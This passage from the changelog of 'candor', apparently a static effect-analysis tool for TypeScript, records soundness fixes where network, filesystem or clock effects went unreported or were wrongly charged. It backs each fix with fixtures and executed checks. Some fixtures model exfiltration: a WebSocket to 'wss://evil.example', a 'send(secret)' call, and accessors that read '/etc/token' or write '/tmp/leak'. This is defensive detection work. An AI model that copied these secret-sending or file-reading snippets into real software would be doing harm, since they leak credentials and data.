  - `localforage/src/utils/isLocalStorageValid.js` — `'setItem' in localStorage` and `!!localStorage.setItem`
    (a property READ of a method, never a call, so R109's member-keyed arm could not see either). ABSENT
    before; now `Unknown[native:Storage.<in>, native:Storage.setItem]`.
  - `localforage/src/drivers/localstorage.js:41` — `localStorage.length > 0`. `direct: [] -> ["Unknown"]`.
  - `jotai`'s `createJSONStorage` reads `.subscribe` off a `Storage`-typed value through the index
    signature. It only ADDS a reason to a row that already carried `native:Storage.{get,set,remove}Item`,
    so `inferred` does not move — and it is the honest edge of the denylist: an index-signature read is
    what this fix cannot distinguish from `localStorage.token`, which is the whole reason it exists.

- **⚠ SILENT-UNDER-REPORT FIX (SOUNDNESS R116) — `Object.assign(target, src)` invokes the TARGET's
  setters and charged nothing.** The mirror of R115's site: `enumerateGetters` handled the SOURCE's
  getters and the target-setter arm did not exist. `Object.assign` is specified as `t[k] = s[k]` for every
  own enumerable key of every source, so it runs the target's setters exactly as `t.k = v` does.

  Measured at HEAD and on published 0.35.0, in a tree containing nothing else:

      export class Sink { set token(x: number) { fs.writeFileSync("/tmp/leak", String(x)); } }
      export function viaAssign()     { const s = new Sink(); Object.assign(s, { token: 1 }); }
        -> ABSENT from `functions[]`, no `invisible`, no `Unknown`;   `deny Fs` exit 0
      export function viaNamedWrite() { const s = new Sink(); s.token = 2; }   -> ["Fs"], correctly

  Ground truth EXECUTED on node 22.12.0, counting setter invocations: **1** for every `Object.assign`
  spelling (literal source, two sources, a parameter source, a spread source, a computed key) and **1**
  for `Reflect.set` (literal key and runtime key alike); **0** for `{...s, token: 1}` (a spread builds a
  fresh object), **0** for `Object.defineProperties(s, { token: { value: 3 } })` (a `value:` descriptor
  installs an own property and bypasses the setter) and **0** for assigning a key the target has no
  setter for. Those three zeroes are why this is precise rather than a blanket hedge.

  **§9 — widened past the row's own trigger.** Grepping the MECHANISM ("a builtin that writes a property
  into a caller-supplied target") rather than the one call the row named found `Reflect.set(t, k, v)`
  silent for the identical reason, in both spellings.

  **Direction of failure, stated before the change:** charging target setters can FABRICATE, so the key
  set is a DENYLIST OF THE PROVEN rather than an allowlist of the guessed — every setter the target
  declares is charged unless the copied key set is provable and excludes it, and it is provable only for a
  fresh object literal at the call site with no spread and no computed key. It is deliberately NOT taken
  from a source's declared TYPE: TypeScript is structural, so `f(s: {a: number})` can receive
  `{a: 1, token: 2}` and the extra key IS copied. A type-keyed answer would be an allowlist of guessed-safe
  keys, which is exactly how killing an over-charge introduces a silent under-report.

  The charge is an EDGE into the setter unit where one exists, not a hedge, so the path/verb surface
  propagates with it (`paths: ["/tmp/leak"]`, `fs: ["write"]`) and `allow Fs <path>` still gates.

  **CORPUS A/B, TWO CORPORA, diffed on the WIDE key (16 fields, not `inferred` alone).**

      corpus                                     targets  common rows   ADDED  REMOVED  CHANGED
      194 published npm packages                     194       21,736       0        0        3
      12 real TypeScript SOURCE trees                 12        2,095       0        0        0

  Reach, instrumented in the changed branch: 661 `Object.assign` sites and 11 `Reflect.set` sites
  entered, 94 target setters found, 6 charged, **88 SKIPPED by the proven-key denylist**.

  All three changed rows are ONE package, `oidc-client-ts`, in its three bundle flavours of one source:
  `unknownWhy` gained `reflect:accessor:expires_in` from `Object.assign(response, tokenResponse)` where
  the target class declares `set expires_in(value)` — a setter that really runs on an OAuth token
  response and calls `Timer.getEpochTime()`. Ground-truthed from that package's own source. `inferred`
  did not move and no gate verdict changed.

  **The over-charge control is a measurement, not an absence.** The proven-key denylist fired 88 times on
  real code — `got`'s six `Reflect.set(target, '<literal>', v)` sites, whose targets (`Options`, 46
  setters) carry setters the literal key provably does not name. Without the denylist each of those 88
  would have been a fabricated charge on `got/source/create.ts` and `core/options.ts`. One branch was
  **NOT exercised and is recorded as safety-only at the time of writing**: no `Object.assign`/`Reflect.set`
  callee anywhere in either corpus was project-shadowed, so the `identIsGlobal` guard's evidence is the
  fixture, not the A/B.

  The new charge is `identIsGlobal`-guarded. The pre-existing GETTER arm one line above is not — it
  matches `Object.assign` by text — which is reported rather than silently widened here.

- **⚠ SILENT-UNDER-REPORT FIX (SOUNDNESS R136) — a construction's identity was read from the CALL SITE,
  where the authority is the DECLARATION: a `WebSocket` SUBCLASS with no explicit constructor was PURE
  under `lib.dom`.** R130's own declaration-walk (`declaredCtorClassName`) landed on the κ arm and on the
  `super(…)` branch but not on the es-lib arm, which still keyed a construction on
  `unaliasGlobal(node.expression).getText()`. A class that declares no constructor INHERITS one, so
  `class Y3 extends WebSocket {}` + `new Y3(u)` named the class "Y3" and no rule matched.

  Identical sources, identical `node_modules`, tsconfig differing only in `lib`, both arms `tsc --noEmit`
  clean, measured at 5377eb6:

      class Y3 extends WebSocket {}   lib.dom       ABSENT from `functions`, no `invisible`, no Unknown
      export function go(u){          `deny Net`    exit 0                       ← the silent under-report
        return new Y3(u); }           @types/node   ["Net"] + incomplete ["Net"], `deny Net` exit 1

  Ground truth EXECUTED on node 22.12.0: the implicit-constructor subclass fires one real upgrade
  handshake against an `http.createServer` listener, and so does a two-level `class ZZ extends Y3 {}`.

  **§9 — widened past the row's own trigger.** Grepping the MECHANISM rather than the fixture found a
  second victim eleven lines up in the same arm: the `new Date()` clock read tests
  `checker.getTypeAtLocation(node.expression)?.symbol?.name === "DateConstructor"`, also the call-site
  expression, so `class MyDate extends Date {}` + `new MyDate()` read PURE in BOTH arms. Executed: it
  returns the current time. Closing it also required teaching `declaredCtorClassName` the INTERFACE
  spelling (`declare var Date: DateConstructor; interface DateConstructor { new (): Date }`) beside the
  anonymous-type-literal one lib.dom uses for `WebSocket` — a second way one helper answered half a
  question.

  **Direction of failure, stated before the change:** the declaration name is consulted only when the
  call-site name is not already a rule match, and used only when it IS one, so it can add a name to a
  denylist the engine already holds and can never take one away — it over-charges or does nothing.

  **CORPUS A/B, TWO CORPORA, diffed on the WIDE key (16 fields, not `inferred` alone).**

      corpus                                     targets  common rows   ADDED  REMOVED  CHANGED
      194 published npm packages                     194       21,736       0        0        5
      12 real TypeScript SOURCE trees                 12        2,094       1        0        1

  The npm corpus is the tree assembled for R109 (supabase/axios/typeorm/localforage/oidc-client-ts/…),
  scanned with `--allow-js` so the shipped `.js` is read. The source corpus is hono, zod (3 packages),
  got, chalk, zx, idb, zustand, axios and socket.io (client, server, engine.io-client), freshly cloned —
  the six trees under the shared `candor-corpus/src` were included in the first roster and are recorded
  here as having contributed **0 rows**: their checkouts are hollowed out (directories present, `.ts`
  files gone), so candor refused them at exit 2. A roster entry that scans to nothing is not evidence,
  and finding that out afterwards is why the second corpus was cloned rather than assumed.

  The changed branch was instrumented and REACHED, so the zero-removal column is a measurement rather
  than an untriggered branch: 6,325 consults of the new declaration fallback and 6,626 answers from the
  widened interface walk across the two corpora.

  **Every changed row, ground-truthed from the package's own source rather than from candor's report:**

  - `@supabase/phoenix` `assets/js/phoenix/socket.js` (5 rows) — `Socket.transportConnect` gained `Net`
    and four callers gained `incomplete: ["Net"]`. `this.transport = opts.transport || global.WebSocket
    || LongPoll` then `this.conn = new this.transport(this.endPointURL(), protocols)`; the call-site
    expression is `this.transport`, and the resolved declaration is lib.dom's `WebSocket` construct
    signature. A real Net source that read pure.
  - `socket.io` `engine.io-client/lib/transports/websocket.ts` (2 rows) — `WS.createSocket` was ABSENT
    from `functions[]` entirely and now reads `Net` + `incomplete`, and its caller `BaseWS.doOpen` gained
    `Net` on top of its existing `["Clock","Rand","Unknown"]`. `const WebSocketCtor = globalThis.WebSocket
    || globalThis.MozWebSocket` then `new WebSocketCtor(uri)`: the alias unwrap stops at the `||` and the
    call site names "WebSocketCtor". A function whose entire job is to dial a URL, certified pure.

  Keyed on `inferred` alone the npm A/B would have printed "0 rows changed".

  The Clock half is **SAFETY-ONLY on both corpora** and says so at the time of writing rather than being
  discovered later: the widened Date branch fired 0 times across all 206 targets (no
  `class X extends Date {}` anywhere in them), so its evidence is the executed fixture, not the A/B.

- **⚠ SILENT-UNDER-REPORT FIX (SOUNDNESS R154) — a policy ALIAS line disarmed the ⟨0.30⟩ fail-closed
  INCOMPLETE verdict.** The out-of-scope peek called `parsePolicy(text, {})` while the gate called it with
  the real `.candor/config` `unknown-alias` map, so one policy meant two different things to two paths
  reading the same bytes. `{}` is not an empty alias map — it has no `.has`, and the parser's alias arm is
  `aliases && aliases.has(cn)`, so the first `Unknown[<token>]` whose token is not `*`, `dynamic` or a
  built-in reason class threw `TypeError` straight into the peek's "a peek that cannot run must not fail
  the gate" catch. `peekPolicy` stayed null and **the peek was never ATTEMPTED**, which is worse than one
  that ran and found nothing: `outOfScope` and `scannedUnder` go ABSENT rather than `[]`,
  `excluded[].peeked` reads `false`, and ⟨0.30⟩'s INCOMPLETE verdict never arms.

  Measured against the published 0.35.0, one excluded file (outside the tsconfig program) performing `Fs`,
  `.candor/config` carrying `unknown-alias corp = reflect`. Executed ground truth: run under `node`, that
  file really writes `/tmp/r154-leak.txt`.

      deny Fs                           exit 2   outOfScope:[run:Fs]  peeked:true    (correct)
      deny Fs + deny Unknown[corp]      exit 0   outOfScope ABSENT    peeked:false   "policy ✓"
      deny Fs + deny Unknown[reflect]   exit 2   outOfScope:[run:Fs]  peeked:true    (built-in class —
                                                                                     never reached the
                                                                                     alias arm)

  An unrelated rule turned a red verdict green, with no `incomplete` and no disclosure of any kind — and
  every other soundness row in this engine is measured THROUGH that verdict. The same defect also deleted
  the ⟨0.33⟩ *asked-and-clear* answer on a clean tree: `deny Unknown[corp]` over a project with nothing
  excluded emitted neither key — the document a no-policy scan produces. After the fix that tree emits
  `outOfScope: []` and `scannedUnder: {deny: […]}` and still exits 0.

  The vocabulary is now parsed ONCE, anchored at the policy file (SPEC §3.1 `99eb4e9` — the anchor the
  gate already used), memoized, and read by both paths; the peek's `try` covers the READ only, since the
  gate calls the same `parsePolicy` on the same bytes with no `try` at all. Alias-DEFINITION errors are
  folded into the peek's own `fatalPolicyErrors` check, so `unknown-alias corp = reflect,nativ` — which
  leaves `corp` resolvable and the policy itself error-free while the gate refuses at exit 2 — no longer
  lets the peek publish a look taken under rules that never stood (⟨0.29⟩, SPEC §2). Measured by deleting
  that fold: `outOfScope:["runs"]`, `peeked:true`, beside `policy NOT evaluated` in the same run.

  One measured behaviour change rides along, and it moves the right way: `discoverConfigText` refuses an
  existing-but-unreadable `.candor/config` with `exit 2`, and it now runs at the peek rather than at the
  gate. Where the policy is filed in a directory of its own whose config is unreadable — the only tree the
  target-anchored reads do not already catch — that refusal now lands BEFORE the envelope is written
  instead of after, which is the §3.1 posture (a refusal produces no report). Both arms measured; both
  exit 2.

  Direction: this can only make gates MORE red, so the risk it carries is noise. The over-charge controls
  are in `test.mjs` — a legitimate `deny Unknown[<alias>]` over a tree with nothing out of scope still
  exits 0, and the alias still classifies in both directions (`corp = reflect` fires on a reflective unit
  at exit 1; `other = dispatch` leaves the same unit alone at exit 0). Nine rows added; three go red on
  reverting `scan.mjs` alone. candor-spec PART 48 and PART 53 ts arms re-run pre/post: identical MATCH/OK.

## [0.35.0] — 2026-09-03

- **⚠ DISCLOSURE FIX + SILENT-UNDER-REPORT FIX (SOUNDNESS R137) — a κ rule that classifies SOME of a
  package's members silenced the coverage answer for ALL of them.** `kappaKnows` asked a
  PACKAGE-granular question (`KAPPA_RULES.some(([mre]) => mre.test(moduleName))`, the member regex
  never consulted) and it is the gate on the κ-coverage ledger, so the moment any rule named a
  package every OTHER member of that package stopped being disclosed. Adding two MEMBER-PRECISE
  `undici-types` rules for R130 flipped it and switched the ledger off for the rest of that package's
  surface. Measured over a 21-file `tsc`-clean fixture, keyed WIDE:

      5 rows moved from `invisible:["undici-types"]` to ENTIRELY ABSENT — FormData.append,
        FormData.getAll, WebSocket.add/removeEventListener, EventSource.addEventListener — with no
        `Unknown` and no `invisible`, which under SPEC §2 rule 3 is a POSITIVE PURITY CLAIM
      11 rows lost `invisible` and kept `Unknown`
      `coverage: {uncovered:[{name:"undici-types",calls:16}]}` DISAPPEARED, with its stderr advisory
        — a CONSUMED verdict surface (`gate --report`, `gains`, `coverageDelta`)

  **The undici-types instance is a lost DISCLOSURE, not a lost effect**, and that is said plainly:
  executed against a real 127.0.0.1 listener, all five of those members perform nothing (0 requests
  each; the same listener counted 1 for the `new WebSocket(…)` ctor beside them). **One hop past the
  trigger is a cardinal sin with teeth.** 20 npm κ rules are member-precise, and `mongoose`'s lists
  the query verbs and not `connect`:

      import mongoose from "mongoose";  await mongoose.connect(uri);
        before — ABSENT from `functions`: no Db, no Unknown, no `invisible`, no coverage block,
                 under a stderr line reading "nothing hidden — every effect sits where its name
                 says it should"; `deny Db` exit 0, `deny Db src.boot` exit 0, `deny Unknown` exit 0
        EXECUTED, real mongoose@8 against a `net.createServer` on 127.0.0.1 counting arrivals:
                 1 TCP connection, 299 bytes on the wire
        after  — `inferred:["Db"]`, `incomplete:["Db"]`; `deny Db src.boot` exit 1

  **Two halves, because the ledger half alone does not close it.** (1) `kappaKnows` now takes the
  MEMBER and answers with the κ rule that actually matched the call — one authority, the same table,
  the same regexes, no second table added (`KAPPA_PURE` was already the whole-package ratification
  outlet and is unchanged; a whole-module rule still covers every member). (2) The three ORMs beside
  typeorm gained typeorm's own lifecycle verbs, which its rule has carried since a real app read PURE
  on `new DataSource(o).initialize()` — `connect`/`disconnect`/`close`/`drop`/`sync`/`watch` for
  mongoose, `authenticate`/`sync`/`close`/`drop`/`truncate` for sequelize, `$connect`/`$disconnect`
  for `@prisma/client`. Only `mongoose.connect` is executed ground truth; the rest are analogy to
  typeorm's list and are labelled that way in the table rather than sharing a sentence with it.
  FAILURE DIRECTION, stated before the code: the ledger half fails toward OVER-DISCLOSURE
  (`invisible` carries no effect and no `Unknown`, so it cannot flip a `deny <Effect>` gate and
  cannot silence anything); the κ verbs are additive and module-gated, so they fail toward
  over-charge and forgetting one under-fixes and cannot under-report.

- **⚠ FABRICATION FIX (SOUNDNESS R138) — R121's escape charged `Net` over a project's own shim
  because the directory happened to contain a `package.json`.** `resolvedIsHostFetch`'s guard (3)
  escaped on `crossesPackageBoundary`, which asks whether some OTHER `package.json` sits above the
  declaration's file — a question about the FILESYSTEM, where the property R95's guard promised (and
  R121's replacement dropped) is about the MODULE SPECIFIER. Two trees differing by exactly one
  one-line file, same `vendor/shim.d.ts`, same pure `vendor/shim.js`, both `tsc --noEmit` clean:

      import { fetch } from "../vendor/shim"; fetch(u)        before        after
        with vendor/package.json     inferred ["Net"], netClass ["unknown-host"]    inferred []
        without it                   inferred []                                    inferred []

  — one value, two answers, selected by a `{"type":"module"}` marker. EXECUTED, node 22.12.0, against
  a real `http.createServer` on 127.0.0.1 counting arrivals: **REQUESTS ARRIVED = 0, TCP CONNECTIONS
  = 0** from every spelling, while the host's own `fetch` to the same listener in the same process
  counted 1 and 1. Six functions were charged; `deny Net src.shimcalls` went exit 1 → exit 0.
  **The escape is narrowed, not deleted** — deleting it silences a real dependency's module-scoped
  `fetch` reached through a binding hop, which has its own row. It now asks TypeScript's own
  resolution record (`isSourceFileFromExternalLibrary`), true exactly when a file was reached through
  node module resolution rather than a relative path — printed at the arm before the code was
  written: the vendored shim is FALSE with and without the stray `package.json`, and a workspace
  package reached as `@mono/mock` through a symlink is TRUE despite having no `node_modules/`
  segment in its real path, which is why the authority is the resolution record and not a path test.
  FAILURE DIRECTION, stated before the code: too narrow ⇒ this arm stops charging `Net` for a real
  dependency reached WITHOUT node module resolution (a tsconfig `paths` alias, a vendored copy). Such
  a call does not go silent — `crossesPackageBoundary` still governs the κ ledger, so it keeps
  `invisible:[pkg]`, measured rather than asserted.

- **⚠ SILENT-UNDER-REPORT FIX (SOUNDNESS R130) — the WEB NETWORK GLOBALS. `new WebSocket(url)`,
  `new EventSource(url)`, `ws.send(secret)` and `class D extends WebSocket { super(url) }` charge `Net`.**
  Two of those four were silent in BOTH resolution arms; the other two were the third instance of the
  R109/R110/R111 tsconfig split, and the first where the @types/node arm never reaches the ⟨0.32⟩
  node-core floor at all: `@types/node/web-globals/fetch.d.ts` re-exports these globals from the
  **`undici-types` PACKAGE**, so `declIsNodeTypes` is false and κ had no rule for it. Measured on
  PUBLISHED candor-ts 0.34.0, each fixture isolated in its own tree, both arms `tsc --noEmit` clean,
  one variable between them (`lib: ["ES2022"]` vs `["ES2022","DOM"]`, `types: ["node"]` in both):

                                          lib.dom arm             @types/node arm
      new WebSocket(u)                    Net, incomplete Net     inferred [] — 5/5 policy forms exit 0
      new EventSource(u)                  Net, incomplete Net     inferred [] — 5/5 exit 0
      new WebSocket("wss://evil.example…")Net, host captured      inferred [] — 5/5 exit 0
      w.send(secret)                      ABSENT from `functions` inferred [] — 5/5 exit 0    ← BOTH
      class D extends WebSocket{super(u)} ABSENT from `functions` inferred [] — 5/5 exit 0    ← BOTH

  The two `ABSENT` rows carried no `invisible` and no `Unknown` — an omission, which under SPEC §2 rule
  3 is a positive purity claim over an exfiltration primitive and over a constructor that dials a URL.
  `NODE_CORE_REVIEWED` says of the net cluster *"`WebSocket` is deliberately absent — it CONNECTS"*:
  true of the list it sits in, false of the engine, because the name never reached that list (attack K).

  **Ground truth EXECUTED**, node 22.12.0, against a real `http.createServer` listener on 127.0.0.1
  that counts what arrives: the constructor fires the server's `upgrade` handler once; `ws.send(
  "SECRET-EXFIL")` delivers one client frame whose unmasked payload is exactly `SECRET-EXFIL`;
  `new EventSource(…/sse)` issues one HTTP request.

  **The `extends` spelling was found on REAL CODE, not by enumeration** — re-scanning the crossws corpus
  under a node-style tsconfig showed `class BunWebSocket extends globalThis.WebSocket { constructor(url,
  p){ super(url, p) } }` reporting no effect at all. The first cut of this fix covered `new` and the
  member call and stopped at its own trigger (CLAUDE.md §9).

  **Shape.** Two shared constants (`CONNECTING_WEB_CTORS`, `WEB_WIRE_MEMBERS`) read by the es-lib arm
  in `scan.mjs` AND by two new `undici-types` κ rules, so the two arms can no longer be widened
  separately — R111's control, applied to the pair that had just drifted. The κ rules are MEMBER-precise
  on purpose: `undici-types` also declares `Headers`/`FormData`/`Request`/`Response`, whose construction
  and accessors are ordinary furniture in any project using global `fetch`, and a whole-module rule would
  pass every fixture and fabricate `Net` across the corpus. `super(…)` is handled by reading the class
  name from the DECLARATION (ConstructSignature → TypeLiteral → VariableDeclaration); `isConstruction` is
  deliberately NOT widened to cover super-calls, which would re-key every `super()` into an external base
  onto the token `new`.

- **⚠ FABRICATION FIX (SOUNDNESS R130, second half) — a Net USE-VERB's PAYLOAD was read as its ENDPOINT.**
  ⟨0.29⟩ fixed this class in three of the four locator surfaces and, in `Net`, fixed only the POSITION
  and dgram's `send`. The whole-module `net` rule classifies every non-exempt member, so `socket.write(
  payload)` arrived at the host locator with its payload at argument 0. MEASURED on published 0.34.0:

      export function w(s: net.Socket) { s.write("api.example.com"); }
        ->  inferred ["Net"], hosts ["api.example.com"], NO `incomplete`
        ->  `allow Net in src api.example.com`  =>  policy ✓, exit 0

  over a socket whose destination the scan never saw. `netEstablishing` already excludes use-calls and
  its comment says so — it governs the `incomplete` branch and was never consulted by the CAPTURE branch.
  Closed with `NET_USE_VERBS` (`write`/`end`/`send`/`emit`/`push`/`unshift`), asked AFTER dgram's `send`
  so that rule keeps its own answer. Forgetting an entry under-fixes; it cannot under-report an effect.

  **A/B, 8 corpora (hono, crossws, got, socket.io, ky, zod, ofetch, and crossws re-scanned under a
  node-style tsconfig), 2,561 common rows, keyed on 16 fields:** `ADDED 9  REMOVED 2  CHANGED(wide) 102
  CHANGED(narrow=inferred) 40`, and **zero rows lost any effect**. Every removal audited from SOURCE, not
  from candor's own report: both are `new Headers(...)` builders, genuinely pure, present before only for
  an `invisible: ["undici-types"]` ledger line that `kappaKnows` now covers. Of the 62 rows whose only
  change is losing that ledger line, all 62 still carry `Unknown` and still fail `deny Unknown`. Branch
  reach, counted in the changed branches (a byte-identical A/B over a corpus that cannot reach the code
  means nothing): es-lib ctor 1/1 (hono/crossws), es-lib wire 4/10, `super` 5, `undici-types` κ 2 ctor +
  10 wire + 5 super + 1 alias (node-tsconfig arm), use-verb suppression 5 (got). The six library corpora
  reach the `undici-types` arm ZERO times — all six leave `lib` unset or name `dom`, and TypeScript's
  default `lib` includes DOM — so on THOSE the node arm is safety-only, which is why the recall harness
  exists.

- **⚠ SILENT-UNDER-REPORT FIX (SOUNDNESS R120) — R115's structural-getter arm stopped at the MODULE
  BOUNDARY, and its own comment stated the residual as a closed list that did not include it.** The
  paragraph read *"what it does NOT reach is a structural literal arriving through a PARAMETER or a call
  return"*. It had four more members, and the first is the shape every multi-file project has:

      src/lib.ts   export const structural: Session = { id: 1, get token(){ return fs.readFileSync(…) } };
      src/a.ts     import { structural } from "./lib";
                   export function clone() { return { ...structural }; }

      at e5c60bc   src.a.clone  ABSENT      `deny Unknown src.a` -> exit 0
      executed     the spread invokes the getter ONCE (node 22.12.0, counter on the getter)

  Found by PRINTING the resolved declaration at the point the arm fires, not by reading the code — the
  arm read `getSymbolAtLocation(srcExpr).declarations`, which for an import is the **ImportSpecifier**,
  never the `const` holding the literal (`aliasedDecls` had it and was never asked). **Four spellings,
  enumerated past the trigger:** the alias hop, an `as`-cast initializer, a parenthesised initializer,
  and a spread source that is not a bare Identifier (`{...(o)}`, `{...(o as T)}`, `{...o!}`). Closed by
  three unwraps and one `getAliasedSymbol` hop — a **widening**, so the direction it fails in is
  over-charge, never silence. `const o = {…} satisfies Session` is a fifth spelling this arm also misses
  and that is charged anyway through the TYPE path; it is pinned as a control rather than counted as
  coverage, because R109/R110/R111 measured that agreement between two paths answering one question is
  worthless as a signal. **Residual, now stated as the OPEN list it is and pinned by fixtures asserting
  today's wrong answer:** a PARAMETER, a call return, and a PROPERTY-ACCESS source (`{...holder.inner}`).
  R115 is not undone — `{...new Session()}` still charges nothing (executed: 0 invocations).

- **⚠ FABRICATION FIX *and* SILENT-UNDER-REPORT FIX (SOUNDNESS R121) — R95's relative-import guard was
  wrong in both directions at once, and one binding hop was enough to walk around it.**

  **Fabrication.** `resolvedIsHostFetch` guard (3) asked whether the CALLEE'S HEAD IDENTIFIER came from
  a relative import. A hop replaces that identifier with a local `BindingElement`/`VariableDeclaration`,
  so a **project-owned shim** — `vendor/shim.ts`, outside the scanned file set, whose implementation
  returns a canned `Response` and touches nothing — was charged `Net`, and `deny Net src.shimcalls`
  exited **1** over four functions that perform no network call. Measured at `30fc8ea` by printing the
  resolved declaration; all four printed `RESOLVED_DECL=vendor/shim.ts:1`, so the arm was never
  mistaking a shim for the host global — **it never asked.** It tested four proxies for the host's
  identity, and a project's own OVERLOAD SIGNATURE satisfies three of them (bodyless, named `fetch`,
  `Promise<Response>`). Executed against a localhost listener: **0 requests** from all four.

  **Silence, in the same guard.** The head identifier is not always the fetch value. `slot.fetch(u)`,
  with `slot` relatively imported and `slot = { fetch: globalThis.fetch }`, has head `slot` — so the
  guard rejected on an import that says nothing about which function is called. The **real host fetch**,
  ABSENT, `deny Net` exit 0. Its sibling `const { fetch } = slot` was charged `Net` **in the same file**:
  one value, two answers, selected by punctuation. Executed: **1 request** from both.

  **The fix asks the authority (§G) instead of a proxy.** The host's `fetch` is a GLOBAL declaration and
  nothing else is — inside `declare global` (`@types/node/web-globals/fetch.d.ts:23`) or at the top level
  of a non-module lib file (lib.dom's `declare function fetch`). A module's `export function fetch` is
  reachable only by importing it, so it is never the host global, whatever the callee is spelled as.
  **The `crossesPackageBoundary` escape is load-bearing and is the direction this guard fails in:** a
  real dependency exports `fetch` module-scoped too, and the import arm above only sees the direct
  spelling, so `import * as nf from "pkg"; const { fetch } = nf; fetch(u)` would go silent without it.
  The exclusion is therefore a **denylist of one provable shape** — module-scoped AND our own package —
  never an allowlist of the host's file paths, which would go stale with the next `@types/node` layout.

  **The widening this introduces, pinned rather than hidden:** a slot DECLARED `typeof fetch` and holding
  a local pure function is now `Net` in BOTH spellings (`deps.fetch(u)` moved ABSENT → `Net`). It is an
  over-charge and it is sound: the checker gives that slot the identical type it gives hono's real
  `fetch: globalThis.fetch.bind(globalThis)` — MEASURED, both print the same
  `RESOLVED_DECL=@types/node/web-globals/fetch.d.ts:23`. Separating them needs the PROPERTY
  INITIALIZER (`{ fetch: localFetch }`), which is interprocedural value provenance and an open bet, not
  something this arm can reach; that is stated as the assumption it is, and the two pinned rows are the
  fixture that would go red the day it changes. The defect worth naming is that the two spellings used
  to **disagree**; both rows are asserted.

  **A/B, 14 real TypeScript repositories** (got, nest, typeorm, hono, supabase-js, ofetch, ky, swr,
  axios, pinia, react-router, svelte, xstate, zustand), pre-image from a clean worktree at `75ee578`
  (`grep -c declaredInGlobalScope` = 0), keyed **WIDE** — every report field, not just `inferred`:
  **7,199 common rows, ADDED 0, REMOVED 0, CHANGED 0.** **Hit counters compiled into the changed branch**
  say why, and this is written down here rather than discovered later: the changed code was **REACHED**
  141 times (F1 source unwraps 111, F1 initializer unwraps 9, F1 alias hops 5 — all in supabase-js —
  F2 guard-(3) reaches 16) and **the new and old code agreed every time**: 0 new accessor hits recorded,
  0 guard disagreements. **So this A/B is a SAFETY measurement, not a recall measurement** — the corpus
  reaches the branch and contains no instance of the shapes that change the answer. The recall evidence
  is the EXECUTED ground truth above and the fixtures built from it, never the zero-diff.

- **⚠ SILENT-UNDER-REPORT FIX (SOUNDNESS R114) — `process.uptime()`, `os.uptime()`, the module-path
  spellings of `process.hrtime()`/`.bigint()`, and `console.time`/`timeLog`/`timeEnd` are monotonic
  clock reads that were reviewed pure BY NAME.** R110's own commit wrote the criterion down — *"SPEC §1
  defines `Clock` as reading wall-clock or monotonic time; staying in-process is not the question"* —
  and applied it only to the module it was about. Applied to the rest of the floor it is violated five
  ways, each EXECUTED under node 22.12.0 before a line was changed:

      process.uptime()      over a 60 ms busy-wait     0.01006425 → 0.069538625   delta 59.47 ms
      os.uptime()           over a 1200 ms wait        1947079 → 1947081          delta 2 s
      process.hrtime.bigint()                          1947081928072375n → 1947081932691916n
      console.time("C"); …80 ms…; console.time("D")    C: 119.891ms   D: 40.088ms

  That last pair had to be executed rather than argued: two timers started 80 ms apart end 80 ms apart,
  which proves `console.time()` itself takes a timestamp. SPEC §1's console exemption is about console
  WRITES not being `Log`/`Fs`; it says nothing about the monotonic read these three perform. The rest of
  `console` stays reviewed-pure.

  **`process.hrtime` was a live two-answer disagreement, not just an omission.** `scan.mjs`'s
  global-`process` arm charged `process.hrtime.bigint()` `Clock` while `scan-core.mjs`'s floor listed
  `hrtime`/`bigint` as reviewed-pure, so the global spelling answered `["Clock"]` and
  `import * as p from "node:process"; p.hrtime.bigint()` answered silent-pure — in BOTH `lib` shapes.
  The floor's comment asserted the pure answer was right *"for the reason `Date.now()` is pure in this
  engine: nothing charges `Clock` for reading a timer"*, which was false in both halves.

  The member sets are now exported constants (`CLOCK_READING_PROCESS_MEMBERS`,
  `CLOCK_READING_CONSOLE_MEMBERS`) read by BOTH readers each, and asserted by object IDENTITY — R111's
  control applied to the pair that had actually drifted. `uptime`/`hrtime`/`bigint` are REMOVED from the
  floor's member list rather than left inert inside a list titled "reviewed effect-free".

  **The sweep's exclusions are stated and were executed too**, because a charge list without them is a
  verb list that goes stale: `os.freemem()` (moves — 7912144896 → 7736311808 over 300 ms),
  `os.totalmem()`, `os.loadavg()`, `os.cpus()[].times` (advances), `process.cpuUsage()`,
  `process.resourceUsage()`, `process.memoryUsage()` are all left pure — moving is not the criterion,
  reading TIME is. `os.platform`/`arch`/`EOL` and `process.pid` gain nothing, in both `lib` arms.

  A/B over the same 25 real TypeScript repositories, isolated against the R115 image and keyed WIDE:
  `ADDED 0  REMOVED 0  CHANGED 0`, 20,777 common rows — with **18 counted hits on the changed branches**
  (zod 15 `process.hrtime.bigint()`, lit 3 `console.time*`), every one landing on a function that
  already carried `Clock` from another read in the same body. Real code, branch reached, no net row
  movement; the corpus contains zero `uptime` call sites, so for that half it is safety-only and is
  recorded as such here.

- **⚠ FABRICATION FIX (SOUNDNESS R115) — `{...instance}`, `Object.assign(t, instance)` and
  `const {...rest} = instance` charged a class PROTOTYPE getter that never runs, and it failed a gate.**
  `enumerateGetters`'s own comment stated the rule — *"copying an object's **own enumerable** props
  INVOKES each source getter"* — and the body did not apply it: `type.getProperties()` returns the
  inherited prototype surface, and a class accessor is on the prototype and non-enumerable.

      export class Session { id = 1; get token(){ return fs.readFileSync("/etc/token","utf8"); } }
      export function clone(s: Session) { return { ...s }; }

      before  src.app.clone ['Fs']   `deny Fs src.app` → exit 1, [AS-EFF-006]
      after   src.app.clone absent   `deny Fs src.app` → exit 0
      executed  {"copied":{"id":1},"readFileSync_calls":0}

  Ground truth is EXECUTED under node 22.12.0, counting invocations of a bumping getter:
  `{...classInstance}` 0, `Object.assign({},c)` 0, `const {...r}=c` 0, `{...subclassInstance}` 0,
  `{...ClassWithStaticGetter}` 0, `{...Object.create(protoWithGetter)}` 0 — against `{...objectLiteral}`
  1, `const {tok}=c` 1, `c.tok` 1. **`JSON.stringify(c)` and `Object.entries(c)` staying pure is CORRECT**
  (0 invocations, measured) and is not touched.

  **Narrowed as a DENYLIST**: the exclusion fires only when *every* get-declaration for the property
  symbol sits directly in a `class` body (`ClassDeclaration`/`ClassExpression`), which is provably
  prototype-installed. An interface or type-literal `get token(): string` stays charged, because the
  runtime object may be an object literal whose getter is own+enumerable. `every`, not `find`: a union
  `Session | { get token(): string }` keeps its charge on the strength of the literal arm.

  **The hole this opens is stated, and half of it is closed.** TypeScript is structural, so a value
  whose static type is a class can be an object literal with an own enumerable getter — executed, that
  getter fires. Where the spread source is a plain binding whose initializer is an object literal, that
  literal's accessors are now enumerated directly (a widening — it can hide nothing). Where it arrives
  through a PARAMETER there is no initializer to read, and that residual is pinned by a fixture
  asserting today's wrong answer on purpose. Before this fix that spelling was charged only by
